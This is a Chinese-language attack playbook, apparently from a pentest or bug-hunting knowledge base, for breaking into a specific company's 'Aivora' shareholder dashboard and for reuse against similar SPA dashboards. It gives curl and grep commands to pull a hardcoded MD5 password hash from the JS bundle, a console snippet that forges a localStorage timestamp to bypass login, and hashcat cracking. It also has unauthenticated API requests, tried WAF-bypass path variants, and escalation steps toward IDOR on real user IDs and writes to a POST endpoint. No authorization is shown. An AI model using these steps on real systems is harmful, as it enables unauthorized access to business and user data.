# Aivora 股东看板：前端硬编码口令 MD5 + 纯客户端鉴权，后端取数无凭据

> 适用：任何「静态 SPA 自带口令门 + 后端裸接口」的看板/大屏类系统。本条是模板级打法，
> 换目标时只需替换域名/bundle 名，判据三步不变。

## 0. 一句话

公开可匿名下载的 Vite bundle 里有 `const zm="<32位md5>"; function Nm(c){return md5(c)===zm}`；
「是否已登录」只查 `localStorage["<app>.auth.expiresAt"]` 是否 > `Date.now()`；
所有后端 `fetch` 都不带 Token/Authorization。⇒ 口令门与会话门都在客户端，删掉/改写即可过，
服务端只剩 WAF 路径规则这一层。

## 1. 前置条件

- 目标站点 HTTPS 可达、无需任何账号/Cookie/Token；
- 浏览器用于观察 localStorage 门；命令行用于取 bundle；
- 本机若有 TUN / fake-IP DNS / 全局代理，curl 必须 `--noproxy '*'` 或显式 `-x socks4a://<出口>:4145`
  （socks4a 让代理解析域名，`--resolve` 只在本地解析时生效），否则可能落到代理拦截页造成假阴性；
- 目标若在 CDN/WAF 后，先确认「首页与静态资源」是否放行——静态资源通常不拦，这正是本条的入口。

## 2. 步骤 A：取首页，拿真实 bundle 名

```bash
curl.exe -sS -k --noproxy '*' -m 30 https://<HOST>/ -D -
```

判据：

- `200`，`<title>` 与业务强相关（本例「Aivora · 股东看板」）；
- HTML 里只有一句 `<script type="module" crossorigin src="/assets/index-<hash>.js">`，无服务端渲染内容。
- **hash 每次构建都会变**，永远现取，不要复用旧文件名。

## 3. 步骤 B：匿名下载 bundle 并定位三处代码

```bash
curl.exe -sS -k --noproxy '*' -m 60 -o bundle.js https://<HOST>/assets/index-<hash>.js
ls -l bundle.js            # 本例 234,985B；几百 KB 属正常
grep -oE 'md5\([^)]*\)' bundle.js | head
grep -oE 'localStorage[^;]{0,120}' bundle.js | head
grep -oE 'https?://[a-zA-Z0-9./_-]+' bundle.js | sort -u | head -50
```

本例命中的原文（minified 直读，未改动）：

```js
const zm="f0d7e824b8cad8b855775a63176dd6ca";   // 口令的无盐 MD5（非明文，可作指纹）
const xm=1440*60*1e3;
const _f="aivora-shareholder.auth.expiresAt";

function Em(c){return Tm.md5(c)}
function Nm(c){return Em(c)===zm}               // ← 口令校验，纯前端

function Of(){const c=window.localStorage.getItem(_f), d=c?Number(c):NaN;
              return Number.isFinite(d)?d:null}
function _m(c=Date.now()){const d=Of();
              return !d||d<=c?(cd(),!1):!0}     // ← 会话门，只比时间戳

function km(c){return `${Wm}${c}`}              // Wm="https://api.aivora.com/bdis"
async function Uf(c,d){const A=await fetch(km(c),d); /* ... */ }

Uf(`/shareholder/dashboard/${c}`)
Uf(`/shareholder/agents/${c}`)
Uf("/shareholder/partner-tags",{method:"POST",headers:{"Content-Type":"application/json"},/* ... */})
```

## 4. 判据（三条同时成立才算坐实）

| # | 判据 | 本例证据 |
|---|------|----------|
| 1 | bundle 内存在「`md5(input) === <常量>`」形式的比较 | `Nm(c){return Em(c)===zm}`，`zm` 为 32hex |
| 2 | 「已登录」由客户端存储/时间戳决定，无服务端票据校验 | 只读 `localStorage["aivora-shareholder.auth.expiresAt"]` 并比 `Date.now()` |
| 3 | 后端请求不带任何鉴权材料 | `Uf()` 只传 `Content-Type`，无 Token/Authorization/签名头/Cookie 依赖 |

三条中任一条不成立就停手（见第 8 节证伪条件）。

## 5. 步骤 C：客户端门（浏览器侧，30 秒）

DevTools Console：

```js
// 1) 看当前门状态
localStorage.getItem('<app>.auth.expiresAt');   // 本例 key 为 aivora-shareholder.auth.expiresAt

// 2) 写一个未来时间戳即视为已登录（无需知道口令）
localStorage.setItem('aivora-shareholder.auth.expiresAt', String(Date.now() + 86400000));
location.reload();
```

页面直接进入看板（渲染的是内置 mock 模板，真实数据需要后端接口成功）。

同时可离线攻击口令：无盐 MD5 → 字典/`hashcat -m 0`。本例对 46 个常见口令
（admin / 123456 / 产品名 / `Product@2026` / shareholder / …）无一命中，**未破解**，
不要把它写成「口令已得到」。

## 6. 步骤 D：数据面（后端是否真的无鉴权）

bundle 内的取数路径即服务端路由，直接照抄：

```bash
curl.exe -sS -k --noproxy '*' -m 30 -D - \
  "https://api.<DOMAIN>/bdis/shareholder/dashboard/d"
curl.exe -sS -k --noproxy '*' -m 30 -D - \
  "https://api.<DOMAIN>/bdis/shareholder/agents/d"
curl.exe -sS -k --noproxy '*' -m 30 -D - -X POST \
  -H 'Content-Type: application/json' --data '{}' \
  "https://api.<DOMAIN>/bdis/shareholder/partner-tags"
```

判读（本例实测）：

| 结果 | 含义 |
|------|------|
| `200` + JSON（含 `net/fee/fund/retRate/userPnl/maxWinUid/maxLossUid`…） | 数据面确实无鉴权，直接拿数据 |
| `403` / `0B` / `Server: CW`（华为云 CW WAF） | **应用层未被验证**：是 WAF 路径规则在挡，不是应用鉴权；标「未测非阴性」 |
| `404` / `548B` / nginx | 路径被边缘规范化后落到静态兜底，换大小写/分号变体通常也是 404 |
| `429` / 89B | 触发边缘频控，先降速/换出口，别判成不存在 |

本例即第 2 行：`403 / 0B / Server: CW`。同类系统的 WAF 绕过尝试（`/Bdis/`、`/bdis;x/`、
`/bdis/..;/`、`X-Forwarded-Host` 换上游、请求走私）在同目标上已被逐项证否，
详见知识库条目 `华为云-cw-waf-边缘-nginx-路径规范化旁路对-bdis-路径段规则整体无效-且-curl---nopr`、
`aivora-www-边缘-xfh-api-换规则链无法解锁-bdis-benefit-inner-rpc-llm`、
`aivora-ingress-2026-11-10-cdn-edge-hwwaf-429-no-entry`——**别重复投**。

## 7. 升级路径（拿到 200 之后）

1. 遍历 `period`（`d`、`2024-01-01`、`w`…）拉全量时间序列；
2. `dashboard` 里的 `maxWinUid` / `maxLossUid` 是真实 userId → 关联同域其它用户面接口做 IDOR；
3. `partner-tags` 是 POST 写面 → 先只发 `{}` 看 DTO 绑定报错（Jackson 全限定类名/字段名），再最小化改一条自控记录。

## 8. 常见失败原因 & 证伪条件

失败/不成立：

- bundle 名猜错（hash 变更）→ 一律从首页 `src=` 现取；
- 用了旧 `zm` 常量去比对新版本 bundle → 版本升级后常量会换；
- 把 `403/0B/Server: CW` 当成「应用拒绝访问」→ 这是 WAF，结论只能写「静态缺陷成立、数据面未测」；
- 本机全局代理/TUN 未排除 → 拿到代理拦截页或空 body，误判；
- 目标改版成 SSR/BFF，HTML 里直接有数据、无 `md5(`/`expiresAt` → 本条不适用。

证伪条件（出现任一条即本条不成立）：

1. bundle 中该 32hex 常量并非口令校验用（`md5()` 比较结果不参与登录分支）；
2. `Nm()` / `_m()` 未被登录组件调用（grep 引用点为 0）；
3. `/bdis/shareholder/*` 的 fetch 实际携带服务端签发凭据，或另有拦截器统一加鉴权头（bundle 内存在 header 拼接）。

本例三处代码直读，均未出现上述情形。

## 9. 影响边界（如实写报告）

- **已证**：口令哈希泄露（可离线爆破）、鉴权完全在客户端、后端调用面无凭据；
- **未证**：未取得任何股东经营数据（被 WAF 拦，未测非阴性），未破解口令；
- 定级参考：中危（CWE-798 硬编码凭据 + CWE-602 客户端安全依赖）。一旦 WAF 规则变更、或从
  CDN 回源段/内网发起，即升级为「无鉴权读取经营与用户标识数据」。